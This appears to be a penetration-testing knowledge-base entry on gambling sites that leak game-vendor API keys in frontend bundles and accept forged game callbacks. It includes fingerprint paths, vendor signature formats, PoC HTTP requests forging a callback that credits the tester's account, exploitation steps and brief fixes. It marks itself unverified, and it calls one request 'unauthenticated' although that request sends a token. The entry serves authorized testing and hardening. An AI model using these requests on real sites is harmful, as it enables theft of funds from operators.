---
title: Third-Party Game / Video Interface Key Leakage and Callback Forgery
cve: None (implementation flaw)
severity: critical
cvss: 8.8
product: White-label sites integrating AG / BBIN / OB and other vendors
versions: Any
ports: 80, 443
keywords: game vendor, api key, video, credit transfer, callback, transfer
entry: Frontend exposes vendor key; forge /api/game/callback to credit funds
verified: false
sources: Compiled from public material (implementation flaw class, no CVE; field names/algorithms per vendor integration docs)
---

## Fingerprint

```
/api/game/balance?platform=AG     /api/game/transfer
/api/game/callback                /api/game/launch?platform=BBIN
agent, secret, apiKey, vendorId appearing in frontend /config.js /env.js /static/js/*.map
```

## Prerequisites

- An authorized account; ability to read frontend assets (most sites bundle vendor parameters into the H5 package).
- Callback signature formats vary by vendor, **follow the integration docs**; three common patterns (do not force one vendor's fields onto another):

```
AG family    : params=<a=b&c=d>&key=<secret>       → sign = MD5(params+key) or HMAC-SHA256
BBIN family  : form fields + key                    → sign = MD5(sorted concatenation + key)
OB / in-house: JSON body + header X-Sign            → HMAC(body, secret)
General indicators: account / amount / orderNo / sign / key all appear in the callback
Sorting/encoding: most vendors require parameters sorted by key ascending, URL-encoded once, lowercase signature, timestamp within a 5-10 minute window (per integration docs)
```

## PoC

```http
### 1) Unauthenticated transfer/credit (move own balance into the game or the reverse)
POST /api/game/transfer HTTP/1.1
Authorization: Bearer <token>
Content-Type: application/json

{"platform":"AG","amount":100,"direction":"in"}

### 2) Forge a vendor callback to credit own account (negative control first: check whether a bad sign gets rejected)
POST /api/game/callback HTTP/1.1
Content-Type: application/x-www-form-urlencoded

account=<own account>&amount=1000&orderNo=TEST123&sign=whatever
#  Expected: 200/success ⇒ no signature verification; 401/403 ⇒ verification present, re-sign correctly with the leaked key and retry
```

## Exploitation Steps

1. Extract `vendor key`, `agent`, `apiUrl` from the frontend bundle / sourcemap (this step often succeeds outright).
2. **Negative control first**: flip one character of `sign` — if rejected (invalid signature), signature verification exists; re-sign correctly with the leaked key. If accepted, record "no signature verification".
3. When signature verification exists, also check **source IP**: whether the callback only accepts vendor egress ranges (test with your own server within the authorized scope and see if it is rejected).
4. For `transfer`, check for server-side signature/balance validation; without validation, balance can be moved in both directions.
5. Chaining: `callback` credit → place bet → use `withdraw-approval-idor.md` to verify financial impact; for quantification, borrow from `payment-notify-forgery.md`'s "status change + balance change both hold" and "ceiling = single amount × replayable count".
6. Evidence: request + before/after balance; use only your own account; void test orders.

## Fix and Mitigation (Hardening)

- Store vendor key/secret server-side only, never in the frontend bundle; H5 gets only a temporary token.
- Enforce callback signature verification (per vendor docs) + source IP allowlist + idempotency (orderNo uniqueness).
- Bidirectional authentication on the transfer endpoint (member token + server-side signature).

## References

- Vendor callback signature verification docs (AG/BBIN/OB common patterns); OWASP A04.
